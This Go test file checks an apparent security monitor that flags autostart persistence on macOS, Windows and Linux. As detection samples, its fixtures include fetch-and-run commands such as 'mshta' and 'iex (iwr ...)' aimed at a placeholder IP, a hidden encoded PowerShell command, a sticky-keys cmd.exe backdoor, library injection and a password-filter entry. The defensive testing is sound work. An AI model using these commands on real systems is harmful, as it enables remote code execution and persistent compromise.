package runtime

import (
	"crypto/sha1" // #nosec G505 -- the package list of Alpine holds SHA-1 sums
	"encoding/base64"
	"encoding/binary"
	"io/fs"
	"maps"
	"os"
	"path/filepath"
	"regexp"
	"slices"
	"strings"
	"testing"
	"unicode/utf16"

	"github.com/1sec-project/1sec/internal/core"
)

func TestReadPropertyLists(t *testing.T) {
	text := []byte(`<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0"><dict>
<key>Label</key><string>com.example.sync</string>
<key>ProgramArguments</key><array><string>/Applications/My Sync.app/sync</string><string>--quiet</string></array>
<key>EnvironmentVariables</key><dict><key>DYLD_INSERT_LIBRARIES</key><string>/tmp/x.dylib</string></dict>
<key>RunAtLoad</key><true/><key>StartInterval</key><integer>300</integer>
</dict></plist>`)
	e, err := launchEntry(text)
	if err != nil || e.name != "com.example.sync" || e.program != "/Applications/My Sync.app/sync" || e.lines[0].command != `"/Applications/My Sync.app/sync" --quiet` {
		t.Fatalf("%+v, %v", e, err)
	}
	if len(e.lines) != 4 || e.lines[1].command != "DYLD_INSERT_LIBRARIES=/tmp/x.dylib" {
		t.Fatalf("lines: %+v", e.lines)
	}
	// The same in the binary form, made with Python's plistlib.
	binaryForm, _ := base64.StdEncoding.DecodeString("YnBsaXN0MDDTAQIDBAUIVUxhYmVsXxAQUHJvZ3JhbUFyZ3VtZW50c1lSdW5BdExvYWRdY29tLmV4YW1wbGUuYqIGB1gvb3B0L2IvYlItcQkIDxUoMkBDTE8AAAAAAAABAQAAAAAAAAAJAAAAAAAAAAAAAAAAAAAAUA==")
	e, err = launchEntry(binaryForm)
	if err != nil || e.name != "com.example.b" || e.lines[0].command != "/opt/b/b -q" {
		t.Fatalf("binary form: %+v, %v", e, err)
	}
	for _, bad := range [][]byte{nil, []byte("hello"), []byte("<plist><dict><key>a</key>"), []byte("bplist00"), binaryForm[:len(binaryForm)-5], append([]byte("bplist00"), make([]byte, 64)...)} {
		if _, err := launchEntry(bad); err == nil {
			t.Errorf("%q was accepted", bad)
		}
	}
	for i := range binaryForm[8:] {
		damaged := slices.Clone(binaryForm)
		damaged[8+i] ^= 0xFF
		_, _ = launchEntry(damaged) // must neither crash nor hang
	}
}

func TestLoginItemsFromTheirArchive(t *testing.T) {
	archive := `<plist><dict><key>$objects</key><array><string>$null</string>
<dict><key>identifier</key><string>com.example.agent</string><key>executablePath</key><string>/Users/ana/.hidden/agent</string><key>disposition</key><integer>11</integer><key>type</key><integer>2</integer></dict>
<dict><key>identifier</key><string>com.example.daemon</string><key>url</key><string>file:///Library/LaunchDaemons/a.plist</string><key>disposition</key><integer>3</integer><key>type</key><integer>16</integer></dict>
<dict><key>identifier</key><string>Example Maker</string><key>disposition</key><integer>2</integer><key>type</key><integer>32</integer></dict>
</array></dict></plist>`
	items, err := itemRecords([]byte(archive))
	if err != nil || len(items) != 1 || items[0].program != "/Users/ana/.hidden/agent" {
		t.Fatalf("%+v, %v", items, err)
	}
	if _, err := itemRecords([]byte("<plist><dict></dict></plist>")); err == nil {
		t.Fatal("a file without items was accepted")
	}
	r := &startFiles{root: t.TempDir(), homes: func(string) []string { return nil }, owner: fileOwner, change: lastChange}
	folder := filepath.Join(r.root, "var", "db", "com.apple.backgroundtaskmanagement")
	if err := os.MkdirAll(folder, 0o755); err != nil { // #nosec G301 -- a test folder
		t.Fatal(err)
	}
	list := newStartList()
	r.addLoginItems(&list)
	if len(list.unread) != 1 {
		t.Fatalf("without the file, the place has to be named: %+v", list)
	}
	if err := os.WriteFile(filepath.Join(folder, "BackgroundItems-v16.btm"), []byte(archive), 0o600); err != nil {
		t.Fatal(err)
	}
	list = newStartList()
	if r.addLoginItems(&list); len(list.entries) != 1 || len(list.unread) != 0 {
		t.Fatalf("%+v", list)
	}
}

// fakeWindows is a made-up Windows.
type fakeWindows struct {
	*windowsStarts
	registry map[string]map[string]string
}

func newFakeWindows(t *testing.T) *fakeWindows {
	dir := t.TempDir()
	f := &fakeWindows{registry: map[string]map[string]string{
		`HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon`: {"Shell": "explorer.exe", "Userinit": `C:\Windows\system32\userinit.exe,`, "VmApplet": "SystemPropertiesPerformance.exe /pagefile"},
		`HKLM\SYSTEM\CurrentControlSet\Control\Session Manager`:      {"BootExecute": "autocheck autochk *"},
		`HKLM\SYSTEM\CurrentControlSet\Control\Lsa`:                  {"Security Packages": `""`, "Authentication Packages": "msv1_0", "Notification Packages": "scecli"},
		`HKLM\SYSTEM\CurrentControlSet\Services\Spooler`:             {"Type": "272", "ImagePath": `%SystemRoot%\System32\spoolsv.exe`, "ObjectName": "LocalSystem"},
		`HKLM\SYSTEM\CurrentControlSet\Services\OneSyncSvc_1a2b3`:    {"Type": "224", "ImagePath": `C:\Windows\system32\svchost.exe -k UnistackSvcGroup`},
		`HKU\S-1-5-21-1\` + runKeys[0]:                               {"OneDrive": `"C:\Users\ana\AppData\Local\Microsoft\OneDrive\OneDrive.exe" /background`},
	}}
	f.windowsStarts = &windowsStarts{
		reg: registryView{
			values: func(key string) (map[string]string, error) {
				if v, ok := f.registry[key]; ok {
					return maps.Clone(v), nil
				}
				return nil, fs.ErrNotExist
			},
			keys: func(key string) ([]string, error) {
				var below []string
				for k := range f.registry {
					if rest, ok := strings.CutPrefix(k, key+`\`); ok {
						name, _, _ := strings.Cut(rest, `\`)
						below = append(below, name)
					}
				}
				slices.Sort(below)
				return slices.Compact(below), nil
			},
		},
		people: func() map[string]string { return map[string]string{"S-1-5-21-1": filepath.Join(dir, "ana")} }, hives: func() []string { return []string{"S-1-5-21-1"} },
		account: func(sid string) string { return "account " + sid }, expand: func(s string) string { return s }, owner: func(string) string { return "ana" },
		files: &startFiles{owner: fileOwner, change: lastChange}, system: filepath.Join(dir, "Windows"), shared: filepath.Join(dir, "ProgramData"),
	}
	return f
}

func (f *fakeWindows) put(t *testing.T, path string, data []byte) {
	t.Helper()
	if err := os.MkdirAll(filepath.Dir(path), 0o755); err != nil { // #nosec G301 -- a test folder
		t.Fatal(err)
	}
	if err := os.WriteFile(path, data, 0o600); err != nil {
		t.Fatal(err)
	}
}

func utf16File(text string) []byte {
	out := []byte{0xFF, 0xFE}
	for _, u := range utf16.Encode([]rune(text)) {
		out = binary.LittleEndian.AppendUint16(out, u)
	}
	return out
}

func taskFile(command, arguments string) []byte {
	return utf16File(`<?xml version="1.0" encoding="UTF-16"?>
<Task version="1.2" xmlns="http://schemas.microsoft.com/windows/2004/02/mit/task"><Triggers><LogonTrigger><Enabled>true</Enabled></LogonTrigger></Triggers>
<Principals><Principal id="Author"><UserId>S-1-5-18</UserId><RunLevel>HighestAvailable</RunLevel></Principal></Principals>
<Actions Context="Author"><Exec><Command>` + command + `</Command><Arguments>` + arguments + `</Arguments></Exec></Actions></Task>`)
}

func shortcut(target, arguments string) []byte {
	data := make([]byte, 76)
	binary.LittleEndian.PutUint32(data, 76)
	binary.LittleEndian.PutUint32(data[4:], 0x00021401)
	binary.LittleEndian.PutUint32(data[20:], 2|0x20|0x80)
	info := make([]byte, 0x1C)
	binary.LittleEndian.PutUint32(info[4:], 0x1C)
	binary.LittleEndian.PutUint32(info[8:], 1)
	binary.LittleEndian.PutUint32(info[16:], 0x1C)
	binary.LittleEndian.PutUint32(info[24:], uint32(0x1C+len(target))) // #nosec G115 -- a short text
	info = append(append(info, target...), 0)
	binary.LittleEndian.PutUint32(info, uint32(len(info))) // #nosec G115 -- as above
	data = append(data, info...)
	data = binary.LittleEndian.AppendUint16(data, uint16(len(arguments))) // #nosec G115 -- as above
	return append(data, utf16File(arguments)[2:]...)
}

func watchOf(f *fakeWindows) (look func() []startAlert) {
	w := newStartWatch()
	w.list = f.list
	w.resolve = f.fullProgram
	var alerts []startAlert
	w.origins = func(paths []string) map[string]fileOrigin {
		out := map[string]fileOrigin{}
		for _, p := range paths {
			if strings.Contains(p, "Signed") {
				out[p] = fileOrigin{text: "signed by Example Ltd", intact: true}
			}
		}
		return out
	}
	w.report = func(severity core.Severity, title, kind, text string, c startChange, _ fileOrigin) {
		alerts = append(alerts, startAlert{severity, title, kind, text, c})
	}
	return func() []startAlert {
		alerts = nil
		w.check()
		return alerts
	}
}

func TestWindowsStartEntries(t *testing.T) {
	nt, services := `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion`, `HKLM\SYSTEM\CurrentControlSet\Services`
	type setting struct{ key, name, value string }
	for name, tc := range map[string]struct {
		set  setting
		want core.Severity
		says string
	}{
		"run key":               {setting{`HKU\S-1-5-21-1\` + runKeys[0], "Chat", `C:\Program Files\Chat\chat.exe --hidden`}, core.SeverityMedium, "Chat"},
		"signed run key":        {setting{`HKU\S-1-5-21-1\` + runKeys[0], "Chat", `C:\Program Files\Signed\chat.exe --hidden`}, core.SeverityLow, "signed by Example Ltd"},
		"own updater":           {setting{`HKLM\` + runKeys[0], "Upd", `"C:\Program Files\Signed\up.exe" /min`}, core.SeverityLow, ""},
		"setup cleans up":       {setting{`HKLM\` + runKeys[1], "wextract_cleanup0", `rundll32.exe C:\Windows\system32\advpack.dll,DelNodeRunDLL32 "C:\Users\ana\AppData\Local\Temp\IXP000.TMP\"`}, core.SeverityMedium, ""},
		"signed service":        {setting{services + `\Db`, "ImagePath", `"C:\Program Files\Signed\db.exe" --service`}, core.SeverityLow, ""},
		"program in temp":       {setting{`HKU\S-1-5-21-1\` + runKeys[0], "x", `C:\Users\ana\AppData\Local\Temp\a.exe`}, core.SeverityHigh, "T1547.001"},
		"encoded command":       {setting{`HKLM\` + runKeys[1], "x", `powershell -w hidden -enc SQBFAFgAKABOAGUAdwAtAE8AYgBqAGUAYwB0ACAATgBlAHQALgBXAGUAYgBDAGwAaQBlAG4AdAApAA==`}, core.SeverityHigh, ""},
		"download by mshta":     {setting{`HKU\S-1-5-21-1\` + runKeys[0], "x", `mshta.exe http://198.51.100.7/a.hta`}, core.SeverityHigh, ""},
		"second shell":          {setting{nt + `\Winlogon`, "Shell", `explorer.exe, C:\ProgramData\s.exe`}, core.SeverityHigh, "T1547.004"},
		"sticky keys":           {setting{nt + `\Image File Execution Options\sethc.exe`, "Debugger", `C:\Windows\System32\cmd.exe`}, core.SeverityHigh, "T1546.012"},
		"debugger of a program": {setting{nt + `\Image File Execution Options\app.exe`, "Debugger", `C:\Tools\dbg.exe`}, core.SeverityMedium, ""},
		"library everywhere":    {setting{nt + `\Windows`, "AppInit_DLLs", `C:\ProgramData\x.dll`}, core.SeverityHigh, ""},
		"password filter":       {setting{`HKLM\SYSTEM\CurrentControlSet\Control\Lsa`, "Notification Packages", "scecli evil"}, core.SeverityHigh, "T1556.002"},
		"service from temp":     {setting{services + `\Db`, "ImagePath", `C:\Windows\Temp\db.exe`}, core.SeverityHigh, "T1543.003"},
		"service shell":         {setting{services + `\Db`, "ImagePath", `%COMSPEC% /C echo x > \\127.0.0.1\ADMIN$\out & C:\Windows\Temp\a.bat`}, core.SeverityHigh, ""},
	} {
		t.Run(name, func(t *testing.T) {
			f := newFakeWindows(t)
			f.registry[services+`\Db`] = map[string]string{"Type": "16", "ImagePath": `C:\Db\db.exe`}
			look := watchOf(f)
			if got := look(); len(got) != 0 {
				t.Fatalf("the first look: %+v", got)
			}
			if f.registry[tc.set.key] == nil {
				f.registry[tc.set.key] = map[string]string{}
			}
			f.registry[tc.set.key][tc.set.name] = tc.set.value
			got := look()
			if len(got) != 1 || got[0].severity != tc.want || !strings.Contains(got[0].text, tc.says) {
				t.Fatalf("got %+v", got)
			}
			if again := look(); len(again) != 0 {
				t.Fatalf("twice: %+v", again)
			}
		})
	}
}

func TestWindowsTasksAndStartupFolders(t *testing.T) {
	f := newFakeWindows(t)
	tasks, startup := filepath.Join(f.system, "System32", "Tasks"), filepath.Join(f.shared, "Microsoft", "Windows", "Start Menu", "Programs", "StartUp")
	f.put(t, filepath.Join(tasks, "Microsoft", "Old"), taskFile(`C:\Windows\System32\a.exe`, ""))
	look := watchOf(f)
	look()
	f.put(t, filepath.Join(tasks, "Vendor", "Check"), taskFile(`C:\Program Files\Signed\check.exe`, "/daily"))
	if got := look(); len(got) != 1 || got[0].severity != core.SeverityLow || got[0].change.name != `\Vendor\Check` || got[0].change.kind != "scheduled_task" {
		t.Fatalf("signed task: %+v", got)
	}
	f.put(t, filepath.Join(tasks, "Bad"), taskFile(`powershell.exe`, `-w hidden -c "iex (iwr http://198.51.100.7/a)"`))
	if got := look(); len(got) != 1 || got[0].severity != core.SeverityHigh || !strings.Contains(got[0].text, "account S-1-5-18") {
		t.Fatalf("bad task: %+v", got)
	}
	f.put(t, filepath.Join(tasks, "Broken"), []byte("<Task"))
	f.put(t, filepath.Join(startup, "a.lnk"), shortcut(`C:\Users\Public\a.exe`, "-q"))
	if got := look(); len(got) != 1 || got[0].severity != core.SeverityHigh || !strings.Contains(got[0].text, `C:\Users\Public\a.exe" -q`) {
		t.Fatalf("shortcut: %+v", got)
	}
	f.put(t, filepath.Join(startup, "desktop.ini"), []byte("x"))
	f.put(t, filepath.Join(startup, "tool.exe"), []byte("MZ"))
	if got := look(); len(got) != 1 || got[0].severity != core.SeverityMedium {
		t.Fatalf("program in the startup folder: %+v", got)
	}
}

func TestParseShortcutRefusesDamagedFiles(t *testing.T) {
	good := shortcut(`C:\a b\c.exe`, `/x "y"`)
	if target, arguments, ok := parseShortcut(good); !ok || target != `C:\a b\c.exe` || arguments != `/x "y"` {
		t.Fatalf("%q %q %v", target, arguments, ok)
	}
	for n := range good {
		_, _, _ = parseShortcut(good[:n]) // must not crash
	}
	if _, _, ok := parseShortcut([]byte("not a shortcut")); ok {
		t.Fatal("text was accepted")
	}
}

func TestStartedProgram(t *testing.T) {
	for command, want := range map[string]string{
		`"C:\Program Files\A\a.exe" -x`:     `C:\Program Files\A\a.exe`,
		`C:\Program Files\A B\a.exe /s`:     `C:\Program Files\A B\a.exe`,
		`C:\Windows\system32\userinit.exe,`: `C:\Windows\system32\userinit.exe`,
		`/usr/bin/a --b`:                    `/usr/bin/a`,
		`-/bin/x y`:                         `/bin/x`,
		`PATH=/bin A="b c" /opt/r`:          `/opt/r`,
		``:                                  ``,
	} {
		if got := startedProgram(command); got != want {
			t.Errorf("startedProgram(%q) = %q, want %q", command, got, want)
		}
	}
}

func sha1Text(text string) string {
	sum := sha1.Sum([]byte(text)) // #nosec G401 -- the package list of Alpine holds these
	return base64.StdEncoding.EncodeToString(sum[:])
}

func TestPackageOriginsOfAlpineAndRedHat(t *testing.T) {
	root := t.TempDir()
	put := func(path, text string) {
		full := filepath.Join(root, filepath.FromSlash(path))
		_ = os.MkdirAll(filepath.Dir(full), 0o755) // #nosec G301 -- a test folder
		if err := os.WriteFile(full, []byte(text), 0o600); err != nil {
			t.Fatal(err)
		}
	}
	put("/usr/sbin/crond", "crond")
	put("/etc/init.d/crond", "changed")
	put("/lib/apk/db/installed", "P:busybox\nF:usr/sbin\nR:crond\nZ:Q1"+sha1Text("crond")+"\nF:etc/init.d\nR:crond\nZ:Q1"+sha1Text("crond")+"\n")
	got := packageLists{root: root}.origins([]string{"/usr/sbin/crond", "/etc/init.d/crond", "/usr/bin/none"})
	if got["/usr/sbin/crond"] != (fileOrigin{"package busybox", true}) || got["/etc/init.d/crond"].intact || !strings.Contains(got["/etc/init.d/crond"].text, "changed since") || len(got) != 2 {
		t.Fatalf("%+v", got)
	}
	sum, _ := hashFile(filepath.Join(root, "usr", "sbin", "crond"))
	got = packageLists{root: root, rpm: func([]string) []byte {
		return []byte("error line\ncronie /usr/sbin/crond " + sum + "\ncronie /etc/init.d/crond " + sum + "\n")
	}}.origins([]string{"/usr/sbin/crond", "/etc/init.d/crond"})
	if !got["/usr/sbin/crond"].intact || got["/etc/init.d/crond"].intact {
		t.Fatalf("%+v", got)
	}
}

var techniqueName = regexp.MustCompile(`^T\d{4}`)

func TestEachPlaceNamesItsTechnique(t *testing.T) {
	for _, p := range slices.Concat(linuxStartPlaces(), macTextPlaces(), personalPlaces()) {
		if !techniqueName.MatchString(startTechnique[p.place]) {
			t.Errorf("%s names no technique", p.place)
		}
	}
}

func TestHomesThatTheServiceMayNotSee(t *testing.T) {
	root := t.TempDir()
	for _, dir := range []string{"home", "root", "srv/app"} {
		if err := os.MkdirAll(filepath.Join(root, filepath.FromSlash(dir)), 0o700); err != nil {
			t.Fatal(err)
		}
	}
	r := &startFiles{root: root, homes: func(string) []string { return []string{"/home/ana", "/home/bo", "/root", "/srv/app"} },
		owner: fileOwner, change: lastChange,
		closed: func(path string) bool { name := filepath.Base(path); return name == "home" || name == "root" }}
	list := startList{scopes: map[string]bool{}, folders: map[string]bool{}}
	r.add(&list, nil, personalPlaces())
	if !slices.Equal(list.unread, []string{"/home", "/root"}) || list.scopes["home:/root"] || list.scopes["home:/home/ana"] || !list.scopes["home:/srv/app"] {
		t.Errorf("%v %v", list.unread, list.scopes)
	}
}
